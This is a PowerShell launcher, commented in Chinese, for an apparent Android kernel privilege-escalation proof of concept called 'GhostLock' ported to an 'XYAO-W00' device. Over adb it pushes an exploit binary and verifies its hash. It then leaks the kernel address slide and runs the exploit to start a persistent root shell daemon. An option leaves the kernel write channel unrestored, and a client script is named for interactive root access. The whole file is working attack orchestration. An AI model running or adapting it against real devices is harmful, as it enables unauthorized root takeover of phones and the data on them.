#!/usr/bin/env pwsh
# XYAO-W00 GhostLock 移植 —— PoC #2：查验后起「持久 root shell daemon」（本 boot 内有效）
# 用法（PowerShell 7）:  pwsh -File .\scripts\poc-shell.ps1 [-Serial 序列号] [-KeepLeak]
#   设备：默认 $env:ANDROID_SERIAL（或 -Serial）；都不给时 adb 自动选唯一设备
#   -KeepLeak：不还原残留的内核写通道（默认会把 user/admin_reserve_kbytes 等 ctl_table 还原）
# 成功后再用 scripts\poc-shell-client.ps1 或:  adb shell /data/local/tmp/xyaw00-poc-shell --client
param([string]$Serial = '', [switch]$KeepLeak)
chcp 65001 | Out-Null
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
$OutputEncoding = [System.Text.Encoding]::UTF8
$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $PSScriptRoot
$name = 'xyaw00-poc-shell'
$bin  = Join-Path $root "bin\$name"
$logdir = Join-Path $root 'logs'
New-Item -ItemType Directory -Force -Path $logdir | Out-Null

if (-not $Serial) { $Serial = $env:ANDROID_SERIAL }
$adbArgs = @(); if ($Serial) { $adbArgs = @('-s', $Serial) }

$st = (& adb devices | Out-String)
if ($Serial) { $online = $st -match ([regex]::Escape($Serial) + '\s+device') } else { $online = $st -match '\sdevice\s' }
if (-not $online) { Write-Host '[-] 设备不在线 (adb devices)'; exit 1 }

# 默认分核写死 CPU 4/8（src/prim/prim.cpp），不允许的 CPU 会让 sched_setaffinity 失败并静默继续未分核。
$cpuLine = (& adb @adbArgs shell 'grep "^Cpus_allowed_list:" /proc/self/status' 2>&1 | Out-String).Trim()
if ($cpuLine -notmatch '^Cpus_allowed_list:') { Write-Host '[-] 读不到 Cpus_allowed_list，无法确认分核所需的 CPU 4/8'; exit 1 }
$cpuSpec = ($cpuLine -replace '^Cpus_allowed_list:\s*', '').Trim()
$allowedCpus = @()
foreach ($part in ($cpuSpec -split ',')) {
    if ($part -match '^(\d+)-(\d+)$') { $allowedCpus += [int]$Matches[1]..[int]$Matches[2] }
    elseif ($part -match '^\d+$') { $allowedCpus += [int]$part }
}
if (($allowedCpus -notcontains 4) -or ($allowedCpus -notcontains 8)) { Write-Host "[-] Cpus_allowed_list 不包含分核所需的 CPU 4/8: $cpuSpec"; exit 1 }

$md5 = (Get-FileHash -LiteralPath $bin -Algorithm MD5).Hash.ToLower()
& adb @adbArgs push $bin "/data/local/tmp/$name" | Out-Null
& adb @adbArgs shell "chmod 755 /data/local/tmp/$name"
$dev = (& adb @adbArgs shell "md5sum /data/local/tmp/$name" | Out-String)
if ($dev -notmatch $md5) { Write-Host "[-] md5 不一致: $dev"; exit 1 }

$o = (& adb @adbArgs shell "LEAK_ONLY=1 /data/local/tmp/$name" | Out-String)
if ($o -notmatch '\(0x([0-9a-fA-F]+) B\)') { Write-Host '[-] LEAK 失败'; Write-Host $o; exit 1 }
$slide = $Matches[1]
Write-Host "[*] slide = 0x$slide"

$ts  = Get-Date -Format 'yyyyMMdd-HHmmss'
$log = Join-Path $logdir "poc-shell-$ts.log"
Write-Host '[*] 跑 XYAO_POC_SHELL=1 ...'
$kl = if ($KeepLeak) { 'XYAO_KEEP_LEAK=1 ' } else { '' }
$out = (& adb @adbArgs shell "${kl}XYAO_POC_SHELL=1 SLIDE=0x$slide /data/local/tmp/$name" 2>&1 | Out-String)
$out | Set-Content -Path $log -Encoding utf8
$out -split '\r?\n' | Where-Object { $_ -match 'XYAO-PROGRESS|XYAO_POC_CHECK|\[check\]|\[persist\]|Root By GhostLock' } | ForEach-Object { $_.TrimEnd() }
if ($out -match '\[persist\] daemon pid') {
    Write-Host "[+] root shell daemon 起来了 -- log: $log"
    Write-Host "    接着: pwsh -File .\scripts\poc-shell-client.ps1        (交互式 root shell)"
    Write-Host "          pwsh -File .\scripts\poc-shell-client.ps1 -Cmd 'id'"
    exit 0
}
Write-Host "[-] 没看到 daemon pid（多半是随机失败，设备会离线）-- log: $log"
exit 2
